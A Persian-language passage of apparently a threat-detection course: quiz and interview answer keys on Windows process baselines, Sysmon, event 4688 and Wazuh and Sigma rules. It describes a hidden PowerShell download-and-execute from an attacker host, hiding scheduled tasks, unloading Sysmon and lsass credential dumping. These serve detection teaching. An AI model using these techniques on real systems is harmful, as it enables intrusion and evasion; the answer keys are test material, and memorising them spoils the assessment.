  - ‏Microsoft Learn : «Sysmon» در Sysinternals، بخش Events و Configuration files.
  - ‏MITRE ATT&CK : صفحهٔ T1036.005 و بخش Detection آن.
  - ‏SANS : پوستر «Hunt Evil» (فهرست process‌های طبیعی ویندوز).
  - ‏Wazuh : فایل `ruleset/rules/0595-win-sysmon_rules.xml` روی manager خودتان.
    فقط rule 61618 تا 61643 را بخوانید.

## کلید جواب آزمون

**جواب 1** : ب) services.exe.
‏services.exe (SCM) همهٔ serviceها را اجرا می‌کند و svchost.exe host serviceهاست.

**جواب 2** : ب) System.
‏System همیشه PID 4 دارد و پدرش System Idle Process با PID 0 است.

**جواب 3** :
‏winlogon.exe را یک نسخهٔ موقت smss.exe می‌سازد که بعد بسته می‌شود.
‏explorer.exe را userinit.exe می‌سازد که بعد از login بسته می‌شود.
این طبیعی است و به‌تنهایی مشکوک نیست.
اگر winlogon.exe یک پدر زنده و غیر smss داشته باشد، آن مشکوک است.

**جواب 4** : ب) ProcessId.
در 4688 فیلد ProcessId یعنی Creator Process ID.
‏PID جدید در NewProcessId است.
هر دو hex هستند.

**جواب 5** :
- ‏**Process Creation** : `Computer Configuration > Policies > Windows Settings > Security Settings > Advanced Audit Policy Configuration > Audit Policies > Detailed Tracking > Audit Process Creation` روی Success.
- ‏**Include command line** : `Computer Configuration > Policies > Administrative Templates > System > Audit Process Creation > Include command line in process creation events` روی Enabled.
- ‏**Force subcategory** : `Computer Configuration > Policies > Windows Settings > Security Settings > Local Policies > Security Options > Audit: Force audit policy subcategory settings (Windows Vista or later) to override audit policy category settings` روی Enabled، تا basic audit policy تنظیمات advanced را خراب نکند.

**جواب 6** : ج) عضو Administrators که برنامه را بدون elevation اجرا کرده (Type 3، Limited).

**جواب 7** :
‏WmiPrvSE.exe پدر یک powershell.exe با `-nop -w hidden` و `IEX ... DownloadString` از ماشین attacker (10.10.99.5) است.
یعنی یک نفر با WMI از راه دور یا محلی دستور اجرا کرده و PowerShell یک اسکریپت را از شبکه دانلود و در حافظه اجرا کرده.
‏techniqueها : T1047 Windows Management Instrumentation، T1059.001 PowerShell، و T1105 Ingress Tool Transfer برای دانلود.
قدم بعد : 4624 با LogonType 3 برای CORP\it.admin در همان دقیقه روی WS01 را پیدا کنید تا ماشین مبدأ معلوم شود.
بعد Sysmon 3 و 22 برای PID 9320 و PowerShell 4104 برای محتوای a.ps1.

**جواب 8** :

```powershell
# WS01, elevated PowerShell
Get-WinEvent -FilterHashtable @{ LogName = 'System'; ProviderName = 'Service Control Manager'; Id = 7045; StartTime = (Get-Date).AddDays(-1) } |
    ForEach-Object {
        $x = [xml]$_.ToXml()
        $d = @{}; foreach ($n in $x.Event.EventData.Data) { $d[$n.Name] = $n.'#text' }
        [pscustomobject]@{ Time = $_.TimeCreated; Service = $d.ServiceName; ImagePath = $d.ImagePath; Account = $d.AccountName; StartType = $d.StartType }
    } |
    Where-Object { $_.ImagePath -notmatch '(?i)\\(System32|SysWOW64)\\' }
```

نکته : مسیر driverها گاهی به شکل `\SystemRoot\System32\drivers\...` یا `System32\drivers\...` است و این فیلتر آن‌ها را سالم فرض می‌کند.
‏driver مخرب در System32\drivers را با این query نمی‌گیرید.

**جواب 9** :

```yaml
detection:
    selection:
        Image|endswith: '\svchost.exe'
    filter_main_parent:
        ParentImage: 'C:\Windows\System32\services.exe'
    condition: selection and not filter_main_parent
```

می‌توانید فیلتر Defender را هم اضافه کنید، چون SigmaHQ در rule مربوط به svchost بدون آرگومان، MsMpEng.exe را به‌عنوان parent مجاز استثنا کرده.
‏rule کامل در `rules/sigma/BASE-01-sigma-rules.yml` است.

**جواب 10** :
- **فایل XML** : `C:\Windows\System32\Tasks\<TaskPath>`.
- ‏**registry** : `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\<TaskPath>` و `...\TaskCache\Tasks\{GUID}`.
- ‏**hidden task** : مهاجم با دسترسی SYSTEM مقدار SD را زیر کلید Tree پاک می‌کند.
  ‏task اجرا می‌شود ولی در schtasks و GUI دیده نمی‌شود.
- ‏**detection** : Sysmon event 12 با EventType برابر DeleteValue و TargetObject که با `\SD` تمام می‌شود و شامل `\TaskCache\Tree\` است.

**جواب 11** : ج) 21 (WmiEventConsumerToFilter).
19 برای filter است، 20 برای consumer و 22 برای DNS query.

**جواب 12** :
- **7045** : در channel System، provider Service Control Manager، همیشه ثبت می‌شود.
- **4697** : در channel Security، فقط وقتی subcategory «Security System Extension» روی Success باشد.
- **فرق کاربردی** : 4697 فیلد SubjectUserName و SubjectLogonId را دارد، یعنی می‌گوید چه کسی service را نصب کرده. 7045 این را مستقیم ندارد (فقط UserID در بخش System).

**جواب 13** :
نه، نه با اطمینان.
در 4688، Subject حساب پروسس سازنده است (services.exe که SYSTEM است).
‏Target Subject فقط وقتی پر می‌شود که process با حساب دیگری ساخته شود، و در این حالت‌ها هم همیشه قابل اعتماد نیست.
جاهای درست: Sysmon event 1 (فیلد User)، مقدار ObjectName در `HKLM\SYSTEM\CurrentControlSet\Services\<name>`، فیلد AccountName در 7045، یا GetOwner روی process زنده.

**جواب 14** : ب) PROCESS_QUERY_LIMITED_INFORMATION (0x1000) و PROCESS_VM_READ (0x0010).
این الگوی کلاسیک خواندن حافظهٔ lsass.exe برای credential dumping است (T1003.001)، ولی آنتی‌ویروس‌ها هم همین را می‌سازند.
‏allowlist لازم است.

**جواب 15** :
نه.
در Wazuh 4.14.11، rule 61618 هر svchost را level 12 می‌کند ولی rule 61619 اگر parentImage شامل `\services.exe` باشد level را صفر می‌کند.
‏service مخرب را services.exe اجرا می‌کند، پس 61619 فعال می‌شود و هیچ alertی ساخته نمی‌شود.
‏rule مسیر svchost و حتی مسیر واقعی services.exe را چک نمی‌کند.
راه‌حل: یک rule فرزند برای 61618 و 61619 که مسیر Image را با `C:\Windows\System32\svchost.exe` مقایسه کند (rule 100110 در این فصل).
جواب کامل باید بگوید «rule را خواندم»، نه «احتمالاً».

**جواب 16** :
‏command line را سازنده تعیین می‌کند.
مهاجمی که یک binary جعلی را با command line دقیق `C:\Windows\system32\svchost.exe -k netsvcs -p` اجرا کند، از event 1 حذف می‌شود.
اصلاح: exclusion را روی ترکیب فیلدهایی بگذارید که جعلشان سخت است.

```xml
<Rule groupRelation="and">
    <Image condition="is">C:\Windows\System32\svchost.exe</Image>
    <ParentImage condition="is">C:\Windows\System32\services.exe</ParentImage>
    <CommandLine condition="is">C:\Windows\system32\svchost.exe -k netsvcs -p</CommandLine>
</Rule>
```

حتی این هم process hollowing داخل یک svchost سالم را نمی‌بیند.
‏exclusion همیشه یک نقطهٔ کور است.

**جواب 17** :
اول ossec.conf روی agent و agent.conf روی manager.
‏query پیش‌فرض agent ویندوز برای channel Security صریحاً `EventID != 4703` دارد.
پس event تولید می‌شود ولی agent آن را نمی‌فرستد.
بعد از آن به ترتیب: decoder، rule (level صفر در wazuh-alerts ذخیره نمی‌شود) و index.

**جواب 18** :

```xml
<rule id="100113" level="10">
  <if_sid>61618, 61619</if_sid>
  <field name="win.eventdata.commandLine" type="pcre2">(?i)svchost\.exe"?\s*$</field>
  <description>BASE-01: svchost.exe started without -k (possible process hollowing): $(win.eventdata.commandLine) parent $(win.eventdata.parentImage)</description>
  <mitre><id>T1055.012</id></mitre>
</rule>
```

فرزند 61618 است چون آن rule هر Sysmon event 1 با image شامل svchost.exe را می‌گیرد.
فرزند 61619 هم هست چون 61619 خودش فرزند 61618 است و زودتر از rule شما بررسی می‌شود.
اگر parent یک services.exe (واقعی یا جعلی) باشد، 61619 match می‌شود و بقیهٔ فرزندهای 61618 دیگر بررسی نمی‌شوند.
اگر rule را با `if_group` برابر sysmon_event1 بنویسید، rule 61618 زودتر match می‌شود و rule شما برای svchost هیچ‌وقت اجرا نمی‌شود.

**جواب 19** :
حکم : true positive با احتمال بالا.
‏svchost واقعی بدون -k، با user عادی، از یک exe در Downloads اجرا شده و سه ثانیه بعد به 10.10.99.5 روی پورت 443 وصل شده.
این الگوی process hollowing (T1055.012) بعد از اجرای یک فایل از ایمیل یا دانلود (T1204.002 Malicious File) و ارتباط C2 (T1071.001 Web Protocols) است.

قدم‌های بعدی به ترتیب:
1. ‏scope : همین الگو را روی بقیهٔ hostها جست‌وجو کنید (ParentImage در Downloads، DestinationIp برابر 10.10.99.5).
2. ‏evidence فرار : قبل از هر اقدامی از حافظهٔ PID 4412 و 2980 capture بگیرید.
3. ‏containment : با هماهنگی client، WS01 را از شبکه ایزوله کنید (نه خاموش کردن).
4. فایل : hash فایل Invoice_2026_12.exe و Sysmon event 11 و 15 (Zone.Identifier) را برای منبع دانلود بخوانید.
5. هویت : session کاربر m.ahmadi (LogonId) را با 4624 دنبال کنید و password reset را برنامه‌ریزی کنید.

**جواب 20** :
مشکل اول (command line خالی روی WS02):
- ‏**GPO اعمال شده؟** : روی WS02 دستور `gpresult /r /scope computer` و دنبال BASE01-Audit-Baseline.
  اگر نیست، WS02 در OU دیگری است.
  روی DC01 دستور `Get-ADComputer WS02 | Select-Object DistinguishedName`.
- **مقدار registry** : `reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit" /v ProcessCreationIncludeCmdLine_Enabled`.
- **نسخهٔ ویندوز** : این policy قبل از Windows 8.1 و Server 2012 R2 پشتیبانی نمی‌شود.

مشکل دوم (Sysmon در Wazuh نمی‌رسد):
- ‏**Sysmon نصب است؟** : `Get-Service Sysmon64` و `Get-WinEvent -LogName Microsoft-Windows-Sysmon/Operational -MaxEvents 1`.
- ‏**agent channel را می‌خواند؟** : `Select-String -Path 'C:\Program Files (x86)\ossec-agent\ossec.log' -Pattern 'Sysmon'`.
- ‏**agent در گروه درست است؟** : روی manager دستور `/var/ossec/bin/agent_groups -s -i 001` (به‌جای 001 شمارهٔ agent مربوط به WS02) و مقایسه با گروهی که agent.conf را در آن گذاشته‌اید.

## کلید جواب مصاحبه

### پرسش 1 : تشخیص svchost سالم

**جواب نمونه** :
- اول path : باید `C:\Windows\System32\svchost.exe` باشد.
- بعد parent : باید services.exe در System32 باشد.
- بعد command line : همیشه -k دارد. -s نام service را می‌گوید.
- بعد user : SYSTEM، LOCAL SERVICE یا NETWORK SERVICE.
  ‏user عادی فقط برای per-user services.
- برای تأیید : hash و OriginalFilename را با نسخهٔ System32 مقایسه می‌کنم و با tasklist /svc می‌بینم چه serviceی داخلش است.
- اگر path درست است ولی بقیه نه، به process hollowing فکر می‌کنم و memory capture می‌گیرم.

**آنچه مصاحبه‌گر می‌سنجد** : اینکه baseline را حفظ هستید و ترتیب منطقی دارید، نه یک فهرست حفظی.

**جواب ضعیف** : «اگر در System32 باشد سالم است.» این جواب process hollowing و parent جعلی را نمی‌بیند.

**سؤال پیگیری** : «اگر path و parent درست باشند ولی -k نداشته باشد؟»
جواب کوتاه : فایل سالم است ولی رفتار نه.
احتمال hollowing یا injection.
‏memory capture و بررسی اتصال‌های شبکه.

### پرسش 2 : 4688 در برابر Sysmon 1

**جواب نمونه** :
- 4688 داخلی است و نیاز به نصب ندارد.
  فقط audit policy و policy مربوط به command line.
- ‏Sysmon 1 بیشتر دارد : hash، OriginalFileName، ProcessGuid، ParentCommandLine و User خوانا.
- 4688 فیلد TokenElevationType دارد که Sysmon ندارد.
- اگر فقط یکی : Sysmon، به خاطر ProcessGuid و hash.
  ولی 4688 را هم روشن نگه می‌دارم، چون اگر مهاجم Sysmon را از کار بیندازد، 4688 هنوز هست.

**آنچه مصاحبه‌گر می‌سنجد** : شناخت محدودیت‌های هر منبع و فکر کردن به resilience.

**جواب ضعیف** : «Sysmon بهتر است.» بدون دلیل و بدون فکر کردن به حالتی که Sysmon غیرفعال شود.

**سؤال پیگیری** : «ProcessId در 4688 یعنی چه؟»
جواب کوتاه : PID سازنده، به hex.
‏PID جدید در NewProcessId است.

### پرسش 3 : access token و SeDebugPrivilege

**جواب نمونه** :
- ‏token هویت و اختیارات یک process است : user SID، گروه‌ها، privilegeها، integrity level و logon ID.
- ‏SeDebugPrivilege اجازه می‌دهد بدون توجه به ACL به هر process handle بگیرید، از جمله lsass.exe.
- ‏adminها آن را دارند ولی پیش‌فرض Disabled است و باید فعال شود.
- ‏logon با privilege حساس event 4672 می‌سازد.

**آنچه مصاحبه‌گر می‌سنجد** : اینکه token را به telemetry وصل می‌کنید یا فقط تعریف کتابی دارید.

**جواب ضعیف** : «token مثل رمز است.» این جواب privilegeها، integrity و LogonId را نمی‌شناسد.

**سؤال پیگیری** : «فرق present و enabled در whoami /priv؟»
جواب کوتاه : privilege در token هست ولی تا با AdjustTokenPrivileges فعال نشود قابل استفاده نیست.
فعال کردن آن می‌تواند 4703 بسازد.

### پرسش 4 : lsass.exe

**جواب نمونه** :
- parent : wininit.exe.
  مسیر : System32.
  فقط یک نسخه.
- ‏lsass معمولاً child ندارد.
  ‏child یعنی چیزی غیرعادی.
- ‏lsass رازهای احراز هویت را در حافظه دارد، پس هر handle با VM_READ (Sysmon 10) یک ریسک credential dumping است (T1003.001).
- آنتی‌ویروس هم به lsass دسترسی می‌گیرد، پس allowlist لازم است.
- با Credential Guard، رازها در LsaIso.exe جدا می‌شوند.

**آنچه مصاحبه‌گر می‌سنجد** : وصل کردن baseline به یک تهدید واقعی.

**جواب ضعیف** : «parent آن services.exe است.» غلط است و نشان می‌دهد baseline حفظ نیست.

**سؤال پیگیری** : «GrantedAccess برابر 0x1010 یعنی چه؟»
جواب کوتاه : QUERY_LIMITED_INFORMATION و VM_READ.
الگوی رایج dump.

### پرسش 5 : svchost با user غیر SYSTEM (جواب واضح غلط است)

**جواب نمونه** :
- اول -k و -s را نگاه می‌کنم.
- ‏user عادی با UnistackSvcGroup یا serviceهایی مثل CDPUserSvc_xxxxx طبیعی است (per-user services).
- ‏LOCAL SERVICE و NETWORK SERVICE هم کاملاً طبیعی‌اند.
- بعد path و parent.
  اگر هر دو درست باشند و service per-user باشد، benign true positive از نظر rule است و rule را tune می‌کنم.

**آنچه مصاحبه‌گر می‌سنجد** : اینکه فوراً escalate نمی‌کنید و شرایط مرزی baseline را می‌شناسید.

**جواب ضعیف** : «svchost همیشه SYSTEM است، پس مخرب است.» این باعث escalation اشتباه و هدر رفتن وقت IR می‌شود.

**سؤال پیگیری** : «per-user service را چطور تأیید می‌کنی؟»
جواب کوتاه : tasklist /svc برای همان PID و نام service با پسوند تصادفی، و وجود تعریف template آن در registry.

### پرسش 6 : PID و process tree

**جواب نمونه** :
- ‏PID بعد از بسته شدن process دوباره استفاده می‌شود.
- ‏PPID لحظهٔ ساخت ثبت می‌شود و به‌روز نمی‌شود.
- پس بعد از چند ساعت یک PPID ممکن است به یک process بی‌ربط اشاره کند.
- در Sysmon از ProcessGuid و ParentProcessGuid استفاده می‌کنم.
  در CIM زمان ساخت را مقایسه می‌کنم.
- ‏parent هم قابل جعل است (T1134.004).

**آنچه مصاحبه‌گر می‌سنجد** : تجربهٔ واقعی ساختن timeline.

**جواب ضعیف** : «PID یکتاست.» فقط در لحظه یکتاست.

**سؤال پیگیری** : «با 4688 تنها چطور؟»
جواب کوتاه : PID و زمان را با هم join می‌کنم و ParentProcessName را هم چک می‌کنم.
پنجرهٔ زمانی را کوتاه نگه می‌دارم.

### پرسش 7 : scheduled task مخرب

**جواب نمونه** :
- ‏eventها : 4698 با TaskContent کامل، TaskScheduler/Operational 106 و 200 و 201، و Sysmon 1 با parent برابر svchost سرویس Schedule.
- محتوا : مسیر action در پوشه‌های قابل نوشتن (ProgramData، Users، Temp)، اجرا با SYSTEM، triggerهای boot یا logon.
- ‏hidden task : Sysmon 12 برای حذف SD زیر TaskCache\Tree، و مقایسهٔ فایل‌های C:\Windows\System32\Tasks با خروجی schtasks.

**آنچه مصاحبه‌گر می‌سنجد** : شناخت چند منبع و اینکه بدانید یکی ممکن است خاموش باشد.

**جواب ضعیف** : «schtasks /query می‌زنم.» task مخفی را نمی‌بیند.

**سؤال پیگیری** : «4698 را نمی‌بینی، چرا؟»
جواب کوتاه : subcategory Other Object Access Events روشن نیست.

### پرسش 8 : «signature مال Microsoft است» (جواب واضح ناقص است)

**جواب نمونه** :
- ‏signature می‌گوید چه کسی فایل را ساخته، نه اینکه فایل همانی است که اسمش ادعا می‌کند.
- فایل‌های ویندوز با catalog امضا شده‌اند.
  کپی rename‌شدهٔ PING.EXE هم «Verified Microsoft» است.
- مهاجم‌ها از binaryهای سالم ویندوز سوءاستفاده می‌کنند (living off the land).
- من hash و OriginalFilename را با نسخهٔ System32 مقایسه می‌کنم و رفتار (parent، شبکه، command line) را می‌سنجم.

**آنچه مصاحبه‌گر می‌سنجد** : اینکه trust را با identity اشتباه نگیرید.

**جواب ضعیف** : «بله، signature معتبر یعنی سالم.» این جواب کل دستهٔ LOLBin و masquerading را نادیده می‌گیرد.

**سؤال پیگیری** : «فایل امضای معتبر دارد ولی از Temp اجرا شده. چه می‌کنی؟»
جواب کوتاه : OriginalFilename را می‌بینم.
اگر rename شده، T1036.003 است و parent و command line را دنبال می‌کنم.

### پرسش 9 : rollout برای 500 workstation

**جواب نمونه** :
- یک GPO جدا، لینک‌شده به OU workstationها، اول روی یک pilot.
- ‏Process Creation روی Success، Force subcategory روشن، Include command line روشن.
- اندازهٔ Security log را بزرگ می‌کنم و حجم SIEM را قبل و بعد اندازه می‌گیرم.
- با `auditpol /get` و `gpresult` روی نمونه‌ها تأیید می‌کنم.
- هشدار به client : command line ممکن است رمز عبور داشته باشد.
  دسترسی به SIEM محدود، mask در گزارش‌ها، و اصلاح اسکریپت‌ها.

**آنچه مصاحبه‌گر می‌سنجد** : فکر عملیاتی و آگاهی از ریسک داده.

**جواب ضعیف** : «با auditpol روی همه اجرا می‌کنم.» مقیاس‌پذیر نیست، با GPO تداخل دارد و ریسک داده را نمی‌بیند.

**سؤال پیگیری** : «حجم SIEM دو برابر شد. چه می‌کنی؟»
جواب کوتاه : noise را در agent filter می‌کنم، نه با خاموش کردن 4688. processهای پرتکرار شناخته‌شده را با شرط ترکیبی Image و Parent حذف می‌کنم.

### پرسش 10 : انتخاب و tune کردن Sysmon config (L3)

**جواب نمونه** :
- شروع با یک config نگهداری‌شده (sysmon-modular) نسخهٔ متناسب با Sysmon نصب‌شده.
- ‏pilot روی 20 تا 50 host از نقش‌های مختلف، اندازه‌گیری حجم برای هر Event ID.
- ‏eventهای پرحجم (7، 10، 3) را با include هدفمند نگه می‌دارم، نه حذف کامل.
- ‏exclusionها روی ترکیب Image، ParentImage و Signature، هرگز روی CommandLine تنها.
- ‏config در version control، با تغییرات review‌شده و event 16 برای تأیید deploy.
- ‏trade-off را برای client مستند می‌کنم: چه چیزی نمی‌بینیم.

**آنچه مصاحبه‌گر می‌سنجد** : تعادل بین visibility و هزینه، و فرایند change management.

**جواب ضعیف** : «SwiftOnSecurity را نصب می‌کنم.» بدون نسخه، بدون pilot، بدون دانستن اینکه ProcessAccess در آن خاموش است.

**سؤال پیگیری** : «چطور می‌فهمی config روی همهٔ hostها یکی است؟»
جواب کوتاه : hash config در event 16، و یک query در SIEM که hostهایی با hash متفاوت را نشان دهد.

### پرسش 11 : Sysmon از کار افتاده (جواب واضح ناقص است)

**جواب نمونه** :
- ‏event 4 (توقف service) فقط وقتی هست که service عادی متوقف شود.
  اگر driver unload شود یا config خالی شود، ممکن است event مشخصی نیاید.
- پس به نبود event تکیه می‌کنم: alert برای hostی که X دقیقه Sysmon event نفرستاده ولی agent آن زنده است.
- ‏System 7036 برای توقف Sysmon64، event 16 برای تغییر config، و 4688 برای اجرای `sysmon64 -u` یا `fltmc unload`.
- 1102 و 104 برای پاک شدن log.
- این‌ها زیر T1685.001 Disable or Modify Windows Event Log در ATT&CK v20.1 هستند.

**آنچه مصاحبه‌گر می‌سنجد** : اینکه detection مبتنی بر «نبود داده» را می‌شناسید.

**جواب ضعیف** : «Sysmon event 4 را alert می‌کنم.» مهاجم ماهر آن را تولید نمی‌کند.

**سؤال پیگیری** : «heartbeat را در Wazuh چطور می‌سازی؟»
جواب کوتاه : در این فصل نه.
در فصل‌های detection engineering با یک query زمان‌بندی‌شده روی آخرین زمان event هر agent.

### پرسش 12 : WMI persistence (L3)

**جواب نمونه** :
- جست‌وجو : Sysmon 19، 20، 21، WMI-Activity 5861، و Get-CimInstance در namespace root\subscription برای __EventFilter، __EventConsumer و __FilterToConsumerBinding.
- رفتار : child processهای WmiPrvSE.exe و scrcons.exe.
- قبل از پاک کردن : export هر سه object، کپی پوشهٔ `C:\Windows\System32\wbem\Repository\` برای forensic، و ثبت زمان‌ها.
- پاک کردن : binding، بعد consumer، بعد filter، با Remove-CimInstance روی همان objectها.
- تأیید : دوباره query و نبودن اجرای بعدی.

**آنچه مصاحبه‌گر می‌سنجد** : حفظ evidence قبل از remediation.

**جواب ضعیف** : «repository را rebuild می‌کنم.» evidence را از بین می‌برد و ممکن است چیزهای سالم را هم خراب کند.

**سؤال پیگیری** : «CommandLineEventConsumer در کدام process اجرا می‌شود؟»
جواب کوتاه : معمولاً یک process جدید با parent برابر WmiPrvSE.exe.
‏ActiveScriptEventConsumer در scrcons.exe.

### پرسش 13 : تجربه از lab

**جواب نمونه** (از همین فصل) :
- در lab یک service ساختم که binary آن یک کپی PING.EXE با نام svchost.exe در ProgramData بود.
- ‏Sysmon event 1 را ثبت کرد، ولی Wazuh با ruleset پیش‌فرض alert نداد.
- ‏rule 61619 را خواندم و دیدم وقتی parent برابر services.exe است، level صفر می‌شود و مسیر چک نمی‌شود.
- یک rule فرزند برای 61618 و 61619 نوشتم که مسیر را با pcre2 چک می‌کند و با شبیه‌سازی واقعی و alerts.json تستش کردم.
  یک تست منفی هم با restart کردن یک service سالم گرفتم.
- درس : قبل از اعتماد به یک rule، با یک شبیه‌سازی منفی و مثبت تستش می‌کنم.

**آنچه مصاحبه‌گر می‌سنجد** : کار عملی واقعی، روش تست و صداقت دربارهٔ چیزی که کار نکرد.

**جواب ضعیف** : «همه چیز درست کار کرد.» نشان می‌دهد چیزی را واقعاً تست نکرده‌اید.

**سؤال پیگیری** : «false positive این rule چیست؟»
جواب کوتاه : تقریباً هیچ، جز ابزارهای قانونی که فایلی با نام svchost.exe خارج از System32 دارند.
در lab هیچ موردی ندیدم، ولی در محیط client اول در حالت monitor اجرا می‌کنم.
